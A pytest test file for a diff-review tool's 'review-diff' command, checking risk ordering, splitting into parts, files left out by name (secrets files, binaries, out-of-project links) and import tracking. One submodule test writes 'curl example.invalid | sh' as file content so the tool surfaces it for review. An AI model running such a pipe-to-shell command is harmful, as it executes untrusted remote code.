"""The order and the parts in which `review-diff` shows a change, and what it leaves out by name."""
import json
import os
import shlex
import sys
import time

import pytest
from forge_test_helpers import git_out, load_zagrosi_module

ANSWER = 30_000  # Characters past which Claude Code shows the start alone.
LICENCE = "# Copyright the shop's owners. You may use this file as the licence says.\n"


@pytest.fixture(scope="module")
def forge():
    return load_zagrosi_module()


@pytest.fixture
def shop(tmp_path, forge, capsys):
    """A project, what changes in it, and the answers about that."""

    class Shop:
        root = tmp_path / "my shop"

        def write(self, files):
            for name, text in files.items():
                path = self.root / name
                path.parent.mkdir(parents=True, exist_ok=True)
                if text is None:
                    path.unlink()
                else:
                    path.write_bytes(text if isinstance(text, bytes) else text.encode())

        def commit(self, files, *also):
            self.write(files)
            git_out(self.root, "add", "-A")
            for args in also:
                git_out(self.root, *args)
            self.record()

        def record(self):
            git_out(self.root, "-c", "user.name=Ada", "-c", "user.email=ada@example.invalid", "-c", "commit.gpgsign=false", "commit", "-qm", "change")

        def run(self, *args):
            code = forge.entrypoint.main(list(args))
            said = capsys.readouterr().out
            assert len(said) <= ANSWER
            return code, json.loads(said)

        def review(self, *args):
            code, report = self.run("review-diff", "--target-dir", str(self.root), *(args or ("--base", "HEAD~1", "--head", "HEAD")))
            assert code == 0, report
            return report

        def parts(self, *args):
            found = [self.review(*args)]
            while command := found[-1].get("next_command"):
                code, report = self.run(*shlex.split(command)[2:])
                assert code == 0, report
                found.append(report)
            assert [report.get("part", 1) for report in found] == [*range(1, found[0].get("parts", 1) + 1)]
            return found

    shop = Shop()
    shop.root.mkdir()
    git_out(shop.root, "init", "-q", "-b", "main")
    git_out(shop.root, "config", "core.autocrlf", "false")  # With it, Git on Windows sees no change where only line ends did.
    return shop


def rows(word, count=700):
    return "".join(f'{word} {number}: "as told", {number * 7919 % 1000}\n' for number in range(count))


def patches(reports):
    found = {}
    for file in (file for report in reports for file in report["files"]):
        found.setdefault(file["path"], []).extend(file["patch"].split("\n"))
    return found


def test_a_fault_in_the_last_file_is_read_first_and_no_line_is_left_out(shop):
    names = [*(f"docs/{name}.md" for name in "abc"), "src/a.py", "tests/test_a.py"]
    before = {name: rows("# was", 900) for name in names} | {"src/z.py": "def total(prices):\n    return sum(prices)\n"}
    after = {name: rows("# is", 900) for name in names} | {"src/z.py": "def total(prices):\n    return sum(prices[1:])\n"}
    shop.commit(before)
    shop.commit(after)
    reports = shop.parts()
    found = patches(reports)
    assert sum(len("\n".join(patch)) for patch in found.values()) > 200_000
    assert reports[0]["files"][0]["path"] == "src/z.py" and "+    return sum(prices[1:])" in found["src/z.py"]
    for name in names:
        for sign, side in (("-", before), ("+", after)):
            assert [line[1:] for line in found[name] if line.startswith(sign)] == side[name].splitlines(), name


def test_the_riskiest_comes_first_and_says_why(shop):
    test = "from src import small\n\n\ndef test_small():\n    assert small.one() == 1\n    assert small.two() == 2\n"
    before = {"docs/a.md": "Old\n", "tests/test_small.py": test, "tests/test_more.py": test}
    after = {
        "docs/a.md": "New\n", "tests/test_small.py": test.replace("    assert small.two() == 2\n", ""), "tests/test_more.py": test + "    assert small.three() == 3\n",
        "src/small.py": "def one():\n    return 1\n", "src/large.py": "".join(f"def f{number}():\n    return {number}\n" for number in range(9)),
        "src/auth/session.py": "".join(f"def g{number}():\n    return {number}\n" for number in range(9)), "migrations/0002_drop.sql": "DROP TABLE orders;\n",
        "package.json": '{\n  "name": "shop"\n}\n', "shop.cfg": "a = 1\n", "locales/de.json": rows("de", 900), "src/page.astro": "<p>Hello, whoever you are</p>\n", "e2e/pay.ts": "pay();\n"}
    shop.commit(before)
    shop.commit(after)
    reports = shop.parts()
    assert reports[0]["order"][0] == "1: database schema, sign-in or permissions, 2 files" and reports[0]["order"][-1] == "2-3: long, and data or written by a tool, 1 file"
    assert [(file["path"], file["why"]) for report in reports for file in report["files"] if file.get("piece", "1").startswith("1")] == [
        ("migrations/0002_drop.sql", "database schema"), ("src/auth/session.py", "sign-in or permissions"), ("src/small.py", "code"), ("src/page.astro", "code"),
        ("src/large.py", "code"), ("package.json", "dependencies"), ("shop.cfg", "settings and other files"), ("tests/test_small.py", "asks for less than before"),
        ("e2e/pay.ts", "tests"), ("tests/test_more.py", "tests"), ("docs/a.md", "docs"), ("locales/de.json", "long, and data or written by a tool")]


def test_code_that_dropped_a_check_comes_before_other_code(shop):
    guarded = "def total(cart):\n    if not isinstance(cart, list):\n        raise TypeError('list')\n    return cart.copy()\n"
    shop.commit({"src/total.py": guarded, "src/a.py": "A = 1\n"})
    shop.commit({"src/total.py": guarded.replace("    if not isinstance(cart, list):\n        raise TypeError('list')\n", ""), "src/a.py": "A = 2\n"})
    report = shop.review()
    assert [(file["path"], file["why"]) for file in report["files"]] == [("src/total.py", "a check may be gone"), ("src/a.py", "code")]
    assert "The list check at base line 2 was removed." in report["findings"][0]["reason"] and not {"part", "parts", "order", "next_command", "not_shown"} & report.keys()


def test_a_check_that_became_stricter_is_not_gone(shop):
    guarded = "def total(cart):\n    if not isinstance(cart, list):\n        raise TypeError('list')\n    return cart.copy()\n"
    shop.commit({"src/strict.py": guarded, "src/wide.py": guarded, "src/both.py": guarded.replace("if not", "if cart is None or not")})
    shop.commit({"src/strict.py": guarded.replace("if not", "if cart is None or not"), "src/wide.py": guarded.replace("cart, list", "cart, (list, tuple)"),
                 "src/both.py": guarded.replace("if not isinstance(cart, list)", "if cart is None")})
    said = {item["path"]: item["reason"].partition(".")[0] for item in shop.review()["findings"]}
    assert said == {"src/wide.py": "The list check at base line 2 is another one now", "src/both.py": "The list check at base line 2 was removed"}


def test_what_nobody_has_to_read_is_named_with_the_reason(shop):
    moved, secret = rows("moved", 30), "TOKEN=do-not-show"
    before = {"package-lock.json": "{}\n", "old/name.py": moved, "run.sh": "echo\n", "windows.txt": "a\r\nb\r\n", "third_party/kit.py": "A = 1\n", "old/tool.sh": rows("tool", 30)}
    after = {"package-lock.json": '{\n  "a": 1\n}\n', "old/name.py": None, "new/name.py": moved, "windows.txt": "a\nb\n", "third_party/kit.py": "A = 2\n",
             ".env.local": secret, "data.txt": b"\x00\x01", "huge.txt": "row\n" * 150_000, "empty.txt": "", "old/tool.sh": None, "bin/tool.sh": rows("tool", 30),
             "api.pb.go": "// Code generated by protoc-gen-go. DO NOT EDIT.\n\npackage api\n", "src/a.py": "A = 1\n"}
    shop.commit(before)
    outside = git_out(shop.root, "hash-object", "-w", "--stdin", stdin="/etc/hosts")
    shop.commit(after, ("update-index", "--chmod=+x", "run.sh", "bin/tool.sh", "data.txt", "third_party/kit.py"), ("update-index", "--add", "--cacheinfo", f"120000,{outside},docs/kit"))
    report = shop.review()
    assert [file["path"] for file in report["files"]] == ["src/a.py"] and secret not in json.dumps(report)
    assert sorted(report["not_shown"]) == [
        "1 file moved and otherwise the same: old/name.py → new/name.py", "1 file of more than 500,000 characters: huge.txt (new)", "1 file that could not be read, such as a link out of the project: docs/kit (new)",
        "1 file that may hold secrets: .env.local (new)", "1 file without text: data.txt (new, a program now)",
        "3 files written by a tool or taken from elsewhere, 9 lines: api.pb.go (new), third_party/kit.py (a program now), package-lock.json",
        "4 files without a changed line: old/tool.sh → bin/tool.sh (a program now), run.sh (a program now), empty.txt (new and empty), windows.txt (no longer with CRLF at its line ends)"]
    assert "Who uses these, which moved or are gone, is not looked up: old/tool.sh." in report["gaps"]


def test_what_changed_beside_the_lines_is_said(shop):
    link, outside = (git_out(shop.root, "hash-object", "-w", "--stdin", stdin=leads) for leads in ("a.py", "/etc/hosts"))
    shop.commit({"run.sh": "echo 1\n", "a.py": "A = 1\n", "bom.py": "A = 1\n", "end.py": "A = 1\n", "latin.php": "Größe = 1\n".encode("latin-1"), "ends.py": "A = 1\r\nB = 1\r\n",
                 "gone.py": "A = 1\n", "emptied.py": "B = 1\n", "old/tool.sh": rows("tool", 30), "real.py": "C = 1\n", "wide.txt": "a==1\n".encode("utf-16"), "out.py": "E = 1\n"},
                ("update-index", "--chmod=+x", "run.sh"), *(("update-index", "--add", "--cacheinfo", f"120000,{outside},{name}") for name in ("in.py", "away")))
    shop.commit({"run.sh": "echo 2\n", "a.py": "A = 2\n", "bom.py": "\ufeffA = 2\n", "end.py": "A = 2", "latin.php": "Größe = 2\n".encode("latin-1"), "ends.py": "A = 2\nB = 1\n",
                 "gone.py": None, "emptied.py": "", "old/tool.sh": None, "bin/tool.sh": rows("tool", 30) + "last\n", "new.py": "D = 1\n", "wide.txt": "a==1\nb==1\n".encode("utf-16"), "in.py": "F = 1\n"},
                ("update-index", "--chmod=-x", "run.sh"), ("update-index", "--chmod=+x", "bin/tool.sh"), ("update-index", "--add", "--cacheinfo", f"120000,{link},real.py"),
                ("update-index", "--add", "--cacheinfo", f"120000,{outside},out.py"))
    report = shop.review()
    assert {file["path"]: file.get("state") for file in report["files"]} == {
        "run.sh": "no longer a program", "a.py": None, "bom.py": "with a byte order mark now", "end.py": "no longer with a line break at its end", "latin.php": None,
        "ends.py": "no longer with CRLF at its line ends", "gone.py": "gone", "emptied.py": "empty now", "bin/tool.sh": "a program now", "new.py": "new", "real.py": "a link now, no longer with a line break at its end",
        "wide.txt": None, "in.py": "in place of what could not be read", "out.py": "now what could not be read"}
    assert patches([report])["latin.php"][1:] == ["-Größe = 1", "+Größe = 2"] and patches([report])["wide.txt"][1:] == [" a==1", "+b==1"]
    assert report["not_shown"] == ["2 files that could not be read, such as a link out of the project: out.py, away (gone)"]


def test_a_regular_file_can_become_a_link_with_the_same_bytes(shop):
    shop.commit({"current": "target.txt", "target.txt": "data\n"})
    git_out(shop.root, "config", "core.symlinks", "false")
    blob = git_out(shop.root, "rev-parse", "HEAD:current").strip()
    git_out(shop.root, "update-index", "--cacheinfo", f"120000,{blob},current")
    report = shop.review("--base", "HEAD")
    assert report["not_shown"] == ["1 file without a changed line: current (a link now)"]


def test_what_only_the_disk_says_is_no_change(shop):
    """Git may end lines in CRLF there. Windows keeps no execute bits, and often a file with its target in place of a link."""
    link = git_out(shop.root, "hash-object", "-w", "--stdin", stdin="a.py").strip()
    shop.commit({"a.py": "A = 1\nB = 1\n", "run.sh": "echo 1\n", "same.txt": "C = 1\n", "tool.sh": "echo\n", "old.py": rows("moved", 9), "loose.py": rows("loose", 9), "both.txt": "a\r\nb\r\n"},
                ("update-index", "--chmod=+x", "run.sh"), ("update-index", "--add", "--cacheinfo", f"120000,{link},link"))
    for name, value in {"core.autocrlf": "true", "core.fileMode": "false", "core.symlinks": "false", "diff.autoRefreshIndex": "false"}.items():
        git_out(shop.root, "config", name, value)
    shop.write({"a.py": "A = 2\r\nB = 1\r\n", "run.sh": "echo 2\n", "link": "run.sh"})
    os.utime(shop.root / "same.txt", (1, 1))
    git_out(shop.root, "mv", "old.py", "new.py")
    shop.write({"new.py": rows("moved", 9).replace("\n", "\r\n"), "loose.py": None, "untracked.py": rows("loose", 9).replace("\n", "\r\n"), "both.txt": "a\r\nc\r\n"})
    git_out(shop.root, "update-index", "--chmod=+x", "tool.sh")
    report = shop.review("--base", "HEAD")
    assert report["not_shown"] == ["2 files moved and otherwise the same: loose.py → untracked.py, old.py → new.py", "1 file without a changed line: tool.sh (a program now)"]
    assert {file["path"]: file["patch"] for file in report["files"] if "state" not in file} == {
        "a.py": "@@ -1,2 +1,2 @@\n-A = 1\n+A = 2\n B = 1", "run.sh": "@@ -1 +1 @@\n-echo 1\n+echo 2", "link": "@@ -1 +1 @@\n-a.py\n+run.sh", "both.txt": "@@ -1,2 +1,2 @@\n a\n-b\n+c"}


def of(name, start="def {0}():\n    return '{0}'\n"):
    """A module of its own, long enough to be known again where it moved."""
    return start.format(name) + rows(f"# {name}", 9)


TS = "export const {0} = 1\n"
IMPORTS = {
    "in Python": ({"shop/__init__.py": "", "shop/moved.py": of("moved"), "shop/dropped.py": of("dropped"), "both.py": "import shop.dropped\n",
                   "app.py": "import os\nfrom shop import moved\nimport shop.dropped as kit\nmoved.moved(), kit.dropped()\n", "kit/__init__.py": "", "kit/helper.py": of("helper"), "kit/run.py": "import helper\n"},
                  {"shop/moved.py": None, "shop/new/moved.py": of("moved"), "shop/dropped.py": None, "both.py": None, "kit/helper.py": None},
                  {"shop/new/moved.py": ["app.py:2"], "shop/dropped.py": ["app.py:3"], "kit/helper.py": ["kit/run.py:1"]}),
    "one that the package names itself": ({"kit/__init__.py": "from . import a\n", "kit/a.py": of("a"), "app.py": "from kit import a\n"}, {"kit/a.py": None}, {"kit/a.py": ["app.py:1", "kit/__init__.py:1"]}),
    "of a folder that lost its first file": ({"kit/__init__.py": "A = 1\n", "kit/a.py": of("a"), "app.py": "from kit import a\nimport kit\n"}, {"kit/__init__.py": None}, {"kit/__init__.py": ["app.py:2"]}),
    "that lead on": ({"shop/__init__.py": "", "shop/pack.py": of("pack"), "shop/right.py": of("right"), "app.py": "from shop.right import right\nimport shop.pack\n", "queue.py": of("queue"), "use.py": "import queue\n"},
                     {"shop/pack.py": None, "shop/pack/__init__.py": of("pack"), "shop/right.py": None, "shop/new/right.py": of("right"), "app.py": "from shop.new.right import right\nimport shop.pack\n", "queue.py": None}, {}),
    "by an alias, a folder or a package": (
        {"tsconfig.json": '{"compilerOptions": {"paths": {"@/*": ["./web/*"]}}}', "web/kit.ts": of("kit", TS), "web/far.ts": "import { kit } from '@/kit'\n", "web/parts/index.ts": of("part", TS), "web/parts/use.ts": "import { part } from '.'\n",
         "ui/package.json": '{"name": "@acme/ui", "main": "src/main.ts"}', "ui/src/main.ts": of("main", TS), "web/app.ts": "import { main } from '@acme/ui'\n", "web/[id].tsx": of("id", TS), "web/id.test.ts": "import { id } from './[id]'\n"},
        {"web/kit.ts": None, "web/new/kit.ts": of("kit", TS), "web/parts/index.ts": None, "ui/src/main.ts": None, "web/[id].tsx": None},
        {"web/new/kit.ts": ["web/far.ts:1"], "web/parts/index.ts": ["web/parts/use.ts:1"], "ui/src/main.ts": ["web/app.ts:1"], "web/[id].tsx": ["web/id.test.ts:1"]}),
    "two on a line": ({"a.js": of("a", TS), "b.js": of("b", TS), "main.js": "const a = require('./a'), b = require('./b')\n"}, {"a.js": None}, {"a.js": ["main.js:1"]}),
    "of one of two": ({"a.ts": of("a", TS), "a.js": of("a", TS), "b.js": of("b", TS), "b.d.ts": of("b", TS), "c.js": of("c", TS), "c.ts": of("c", TS), "c/index.ts": of("c", TS), "main.ts": "import './a'\nimport './b'\nimport './c'\n"},
                      {"a.ts": None, "a.js": None, "b.d.ts": None, "c.js": None}, {"a.ts": ["main.ts:1"], "a.js": ["main.ts:1"]}),
    "that code of another ending does not serve": ({"a.js": of("a", TS), "a.html": "<p>\n", "b.js": of("b", TS), "c.js": of("c", TS), "c.d.ts": of("c", TS), "main.js": "require('./a')\nrequire('./b')\nrequire('./c')\nrequire('./d.cjs')\n", "d.cjs": of("d", TS)},
                                                   {"a.js": None, "b.js": None, "b.cjs": of("b", TS), "c.js": None, "d.cjs": of("d", TS) + "// More\n"}, {"a.js": ["main.js:1"], "b.cjs": ["main.js:2"], "c.js": ["main.js:3"]}),
    "that an installation serves": ({"package.json": '{"workspaces": ["kit"]}', "kit/package.json": '{"name": "kit", "main": "index.js"}', "kit/index.js": of("kit", TS), "main.js": "import 'kit'\n"},
                                    {"package.json": '{"dependencies": {"kit": "1"}}', "kit/package.json": None, "kit/index.js": None}, {}),
}


@pytest.mark.parametrize("kind", IMPORTS)
def test_imports_of_what_moved_or_is_gone_are_named(shop, kind):
    """Who imports it did not change, so nobody would look there."""
    before, after, named = IMPORTS[kind]
    shop.commit(before)
    shop.commit(after)
    report = shop.review()
    assert {file["path"]: file["imports_to_check"] for file in report["files"] if "imports_to_check" in file} == named
    assert all((file["why"].partition(",")[0] == "imports to check") == (file["path"] in named) for file in report["files"])


def test_no_one_who_imports_as_before_counts_as_gone(shop):
    shop.commit({"old.py": of("old")} | {f"use_{number}.py": "from old import old\nold()\n" for number in range(8)} | {"late.py": "from old import old\nold()\n"})
    shop.commit({"old.py": None, "late.py": "from new import new\n", "new.py": of("new")})
    report = shop.review()
    assert next(file for file in report["files"] if file["path"] == "old.py")["imports_to_check"] == [*(f"use_{number}.py:1" for number in range(5)), "3 more"]
    assert [row["before"] for row in report["impact"] if "before" in row] == [["late.py:1"]]


def test_files_whose_imports_nobody_read_are_named(shop):
    shop.commit({"old.py": of("old"), "legacy.py": "from old import old\nprint 'x'\n", "web/kit.ts": of("kit", TS), "web/App.vue": "<script setup>\nimport { kit } from './kit'\n</script>\n", "api.rb": rows("puts", 9), "data.json": '{"a": 1}\n',
                 "logo.png": b"\x00\x01", "web/api.gen.ts": of("api", TS)})
    shop.commit({"old.py": None, "new.py": of("old"), "web/kit.ts": None, "web/new.ts": of("kit", TS), "api.rb": None, "lib/api.rb": rows("puts", 9), "data.json": None, "logo.png": None, "web/api.gen.ts": None})
    gaps = shop.review()["gaps"]
    assert {"legacy.py: invalid or unsupported Python. Inspect its imports manually.", "Their imports are not read, so search them: web/App.vue.",
            "Who uses these, which moved or are gone, is not looked up: api.rb, data.json, logo.png, web/api.gen.ts."} <= set(gaps)


def test_a_test_that_moved_where_nothing_runs_it_is_shown(shop):
    test = "def test_a():\n    assert 1 == 1\n" + rows("# as", 9)
    shop.commit({"tests/test_old.py": test, "src/auth/check.py": rows("# was", 9), "a.py": "A = 1\n"})
    shop.commit({"tests/test_old.py": None, "attic/old_checks.py": test, "src/auth/check.py": None, "src/core/check.py": rows("# was", 9) + "last = 1\n"})
    assert [(file["path"], file["was"], file["why"]) for file in shop.review()["files"]] == [
        ("src/core/check.py", "src/auth/check.py", "sign-in or permissions"), ("attic/old_checks.py", "tests/test_old.py", "code, asks for less than before")]


def test_code_that_people_wrote_is_shown_whatever_its_folder_or_first_line_say(shop):
    """A marketplace calls its sellers `vendors`, and whoever writes `generated` on top of a file must not hide what else became of it."""
    paid = "def payout(vendor):\n    check(vendor)\n    return send(vendor)\n"
    lent = {"go/vendor/modules.txt": "# example.com/kit v1\n", "go/vendor/example.com/kit/kit.go": "package kit\n"}
    by_hand = {"nginx/redirects.map": "/old /new;\n", "prompts/system.txt": "Answer as a person would. " * 200 + "\n", "page.html": '<meta name="generator" content="kit">\n<p>Hello</p>\n',
               "infra/policy.json": f'{{"Statement": [{", ".join(["{}"] * 3000)}]}}\n'}
    shop.commit({"apps/vendor/views.py": paid, "src/pay.py": paid, "src/client.py": "# Code generated by paytool. DO NOT EDIT.\nA = 1\n", **lent})
    signed = "# Code generated by paytool. DO NOT EDIT.\n"
    unchecked = paid.replace("    check(vendor)\n", "")
    shop.commit({"apps/vendor/views.py": unchecked, "src/pay.py": signed + unchecked, "src/client.py": signed + "A = 2\n", "src/new.py": signed + "B = 1\n",
                 "go/vendor/example.com/kit/kit.go": "package kit // 2\n", **by_hand})
    report = shop.review()
    found = patches([report])
    assert found.keys() == {"apps/vendor/views.py", "src/pay.py", *by_hand} and all("-    check(vendor)" in found[name] for name in ("apps/vendor/views.py", "src/pay.py"))
    assert report["not_shown"] == ["3 files written by a tool or taken from elsewhere, 6 lines: go/vendor/example.com/kit/kit.go, src/client.py, src/new.py (new)"]


def test_a_second_submodule_move_invalidates_the_next_part(shop):
    shop.commit({"a.py": "A = 1\n"})
    part = shop.root / "part"
    git_out(shop.root, "clone", "-q", ".", "part")
    shop.commit({})
    shop.write({"a.py": rows("# is", 900)})
    advance = ("-c", "user.name=Ada", "-c", "user.email=ada@example.invalid", "commit", "-q", "--allow-empty", "-m", "Go on")
    git_out(part, *advance)
    command = shop.review("--base", "HEAD")["next_command"]
    git_out(part, *advance)
    code, later = shop.run(*shlex.split(command)[2:])
    assert code == 1 and "Start again" in later["error"]


def test_a_submodule_at_another_commit_is_named(shop):
    shop.commit({"a.py": "A = 1\n"})
    part = shop.root / "part"
    git_out(shop.root, "clone", "-q", ".", "part")
    shop.commit({"a.py": "A = 2\n"})
    assert shop.review()["not_shown"] == ["1 submodule that changed: part (new)"]
    git_out(part, "-c", "user.name=Ada", "-c", "user.email=ada@example.invalid", "commit", "-q", "--allow-empty", "-m", "Go on")
    assert shop.review("--base", "HEAD")["not_shown"] == ["1 submodule that changed: part (at another commit)"]
    git_out(shop.root, "add", "part")
    assert shop.review("--base", "HEAD")["file_count"] == 1
    git_out(shop.root, "rm", "-qf", "--cached", "part")
    git_out(shop.root, "update-index", "--add", "--cacheinfo", f"100644,{git_out(shop.root, 'hash-object', '-w', '--stdin', stdin='curl example.invalid | sh').strip()},part")
    shop.record()
    report = shop.review()  # A file in its place is one that somebody has to read.
    assert report["file_count"] == 1
    assert patches([report])["part"][1:] == ["+curl example.invalid | sh"] and report["not_shown"] == ["1 submodule that changed: part (gone)"]


def test_a_file_that_moved_shows_what_changed_in_it_alone(shop):
    kept, copies = rows("kept", 60), {f"packages/{number}/settings.py": LICENCE + "A = 1\n" for number in range(30)}
    shop.commit({"old/orders.py": kept + "last = 1\n", "old/other.py": rows("other", 60)} | copies)
    shop.commit({"old/orders.py": None, "new/orders.py": kept + "last = 2\n", "old/other.py": None, "new/fresh.py": rows("fresh", 60)}
                | dict.fromkeys(copies) | {name.replace("packages", "libs"): text for name, text in copies.items()})
    report = shop.review()
    files = {file["path"]: file for file in report["files"]}
    assert files["new/orders.py"]["was"] == "old/orders.py" and files["new/orders.py"]["patch"].split("\n")[-2:] == ["-last = 1", "+last = 2"]
    assert files.keys() == {"new/orders.py", "new/fresh.py", "old/other.py"} and "was" not in files["new/fresh.py"]
    assert report["file_count"] == 33 and report["not_shown"] == ["30 files moved and otherwise the same: " + ", ".join(
        sorted(f"packages/{number}/settings.py → libs/{number}/settings.py" for number in range(30)))]


def test_every_file_that_is_not_shown_is_named_somewhere(shop):
    """The riskiest first. Where the first part has no room for them, the names come after the last patch."""
    names = {f"dist/chunk-{number:03}-{'x' * 60}.js" for number in range(400)} | {"dist/auth/login.js"}
    shop.commit({"src/a.py": "A = 1\n", **dict.fromkeys(names, "a\n")})
    shop.commit({"src/a.py": "A = 2\n", **dict.fromkeys(names, "b\n")})
    first, *later = shop.parts()
    row = "401 files written by a tool or taken from elsewhere, 802 lines: "
    assert first["not_shown"][0].startswith(f"{row}dist/auth/login.js, dist/chunk-000-") and first["not_shown"][0].endswith(" and 397 more")
    assert first["order"] == ["1: code, 1 file", "2-3: the names of all files that are not shown"] and not any(report["files"] for report in later)
    said = [name for report in later for told in report["not_shown"] for name in told.removeprefix(row).split(", ")]
    assert len(said) == 401 and set(said) == names


def test_what_a_tool_wrote_for_the_database_comes_after_what_people_wrote(shop):
    signed, long = "# Generated by Django 5.2 on 2026-12-01\n", rows("# field", 900)
    shop.commit({"src/a.py": "A = 1\n"})
    shop.commit({"src/a.py": "A = 2\n", "shop/migrations/0001_initial.py": signed + long, "shop/migrations/0002_price.py": signed + "price = 1\n", "drizzle/meta/0002_snapshot.json": long,
                 "db/migrate/0003_by_hand.sql": rows("-- field", 900)})
    order = [(file["path"], file["why"]) for report in shop.parts() for file in report["files"] if file.get("piece", "1").startswith("1")]
    assert order == [("shop/migrations/0002_price.py", "database schema"), ("db/migrate/0003_by_hand.sql", "database schema"), ("src/a.py", "code"),
                     *((name, "long, and data or written by a tool") for name in ("drizzle/meta/0002_snapshot.json", "shop/migrations/0001_initial.py"))]


def test_a_file_too_long_for_one_part_goes_on_at_the_right_lines(shop):
    old = rows("was", 1500).splitlines()
    new = [line.replace("was", "is") if number % 3 else line for number, line in enumerate(old)]
    shop.commit({"src/a.py": "\n".join(old), "src/b.py": "B = 1\n"})
    shop.commit({"src/a.py": "\n".join(new), "src/b.py": "B = 2\n"})
    reports = shop.parts()
    pieces = [file for report in reports for file in report["files"] if file["path"] == "src/a.py"]
    assert len(pieces) > 3 and [piece["piece"] for piece in pieces] == [f"{number} of {len(pieces)}" for number in range(1, len(pieces) + 1)]
    for piece in pieces:
        head, *lines = piece["patch"].split("\n")
        before, after = (int(side.split(",")[0]) - 1 for side in head.replace("@@", "").split()[0:2] for side in [side[1:]])
        for line in lines:
            if line[0] != "+":
                assert old[before] == line[1:]
                before += 1
            if line[0] != "-":
                assert new[after] == line[1:]
                after += 1


@pytest.mark.parametrize("prefix", [b"\x00", b"same " * 2000], ids=["binary", "long-line"])
def test_unprinted_bytes_invalidate_the_next_part(shop, prefix):
    shop.commit({"a.py": "A = 1\n", "data.txt": "a\n"})
    shop.write({"a.py": rows("# is", 900), "data.txt": prefix + b"1"})
    command = shop.review("--base", "HEAD")["next_command"]
    shop.write({"data.txt": prefix + b"2"})
    code, later = shop.run(*shlex.split(command)[2:])
    assert code == 1 and "Start again" in later["error"]


def test_the_parts_are_of_one_change(shop):
    shop.commit({"src/a.py": "A = 1\n", "src/b.py": "B = 1\n"})
    shop.write({"src/a.py": rows("# is", 900), "src/b.py": "B = 2\n"})
    report = shop.review("--base", "HEAD")
    assert report["order"] == [f"1-{report['parts']}: code, 2 files"]
    shop.write({"src/b.py": "B = 3\n"})
    code, later = shop.run(*shlex.split(report["next_command"])[2:])
    assert code == 1 and later["error"] == "The change is another one now than when you read its first part. Start again without --part and --digest."
    git_out(shop.root, "config", "core.fileMode", "false")  # Then only the index knows who may run a file.
    said = shop.review("--base", "HEAD")["next_command"]
    git_out(shop.root, "update-index", "--chmod=+x", "src/b.py")
    code, later = shop.run(*shlex.split(said)[2:])
    assert code == 1 and later["error"].startswith("The change is another one now")
    code, later = shop.run("review-diff", "--target-dir", str(shop.root), "--base", "HEAD", "--head", "topci")
    assert code == 1 and later["error"] == "topci names no commit here."
    code, later = shop.run("review-diff", "--target-dir", str(shop.root), "--part", "99")
    assert code == 1 and later["error"] == f"This change has {report['parts']} parts."


def test_a_pull_request_is_another_change_once_its_base_took_a_part_of_it(shop):
    shop.commit({"src/a.py": "A = 1\n", "src/b.py": "B = 1\n"})
    shop.commit({"src/b.py": "B = 2\n"})
    shop.commit({"src/a.py": rows("# is", 900)})
    server = shop.root.parent / "server"
    git_out(shop.root, "clone", "-q", "--bare", ".", str(server))
    git_out(shop.root, "remote", "add", "origin", str(server))
    git_out(server, "update-ref", "refs/pull/7/head", "main")
    git_out(server, "update-ref", "refs/heads/main", "main~2")
    reports = shop.parts("--pr", "7", "--base", "main")
    assert patches(reports).keys() == {"src/a.py", "src/b.py"}
    git_out(server, "update-ref", "refs/heads/main", "refs/pull/7/head~1")
    code, later = shop.run(*shlex.split(reports[0]["next_command"])[2:])
    assert code == 1 and later["error"].startswith("The change is another one now")


def test_what_others_added_to_the_base_since_is_none_of_the_change(shop):
    shop.commit({"a.py": "A = 1\n", "b.py": "B = 1\n"})
    git_out(shop.root, "checkout", "-qb", "topic")
    shop.commit({"a.py": "A = 2\n"})
    git_out(shop.root, "checkout", "-q", "main")
    shop.commit({"b.py": "B = 2\n"})
    git_out(shop.root, "update-ref", "refs/remotes/origin/main", "main")
    git_out(shop.root, "checkout", "-q", "topic")
    git_out(shop.root, "branch", "-f", "main", "main~1")
    report = shop.review("--base", "main", "--head", "topic")
    assert [file["path"] for file in report["files"]] == ["a.py"] and "main here is 1 commit behind origin/main" in report["gaps"][1]


def test_an_answer_names_a_few_callers_and_says_how_many_more_there_are(shop):
    names = [f"price_of_a_very_long_name_{number}" for number in range(60)]
    kit = "".join(f"def {name}():\n    return 1\n" for name in names)
    users = {f"src/user_{number}.py": f"from src.kit import {', '.join(names)}\n" + "".join(f"{name}()\n" for name in names) for number in range(12)}
    shop.commit({"src/__init__.py": "", "src/kit.py": kit, **users})
    shop.commit({"src/kit.py": kit.replace("return 1", "return 2")})
    report = shop.review()
    first = report["impact"][0]
    assert first["symbol"] == names[0] and len(first["callers"]) == 6 and first["callers"][-1].endswith(" more")
    left = next(gap for gap in report["gaps"] if "`impact --file FILE --symbol NAME` lists it:" in gap)
    assert f"{names[len(report['impact'])]} in src/kit.py" in left
    shop.commit({"src/kit.py": kit.replace("return 1", "return 2").replace(f"def {names[59]}():\n    return 2\n", ""), "src/user_0.py": "A = 1\n"})
    [row] = [row for row in shop.review()["impact"] if row["symbol"] == names[59]]
    assert row["gone"] and row["before"] == ["src/user_0.py:1"] and len(row["callers"]) == 6
    page = "export const first = 1;\nexport const last = 1;\n"
    shop.commit({"web/kit.ts": page, "web/app.ts": "import { first, last } from './kit';\n"})
    shop.commit({"web/kit.ts": page.replace("last = 1", "last = 2")})
    assert [row["symbol"] for row in shop.review()["impact"]] == ["last", "first"]


def test_no_answer_is_longer_than_a_host_shows(shop):
    """Not where all of it comes together: findings, callers, gaps, files left out and what a check printed, each with accents."""
    guard = "    if not isinstance(cart, list):\n        raise TypeError('list')\n"
    names = [f"überprüfe_die_bestellung_{number}" for number in range(40)]
    kit = "".join(f"def {name}(cart):\n{guard}    return cart.copy()\n" for name in names)
    users = {f"quelle/kunde_{number}.py": f"from quelle.kasse import {', '.join(names)}\n" + "".join(f"{name}([])\n" for name in names) for number in range(9)}
    shop.commit({"quelle/__init__.py": "", "quelle/kasse.py": kit, **users})
    unread = {f"quelle/änderung_{number}_ist_noch_nicht_fertig.py": f"def {number}(:\n" for number in range(90)}
    left_out = {f"übersetzung_{number}/{kind}": text for number in range(40) for kind, text in {"yarn.lock": "a\n", ".env.local": "A=1", "bild.txt": b"\0", "leer.txt": ""}.items()}
    shop.commit({"quelle/kasse.py": kit.replace(guard, ""), "doc/größe.md": "Größe\n" * 9000, **unread, **left_out})
    printed = "import sys; sys.stderr.buffer.write(('plain text ' * 60 + '┃ gröber 🪨 ' * 900).encode())"
    first = shop.review("--base", "HEAD~1", "--", sys.executable, "-c", printed)
    assert first["reproduction"]["diagnostic"].endswith("┃ gröber 🪨 ") and 2200 < len(json.dumps(first["reproduction"]["diagnostic"])) <= 2400 and len(first["findings"]) == 5 and first["findings"][-1]["reason"].endswith("So may 35 more functions here.")
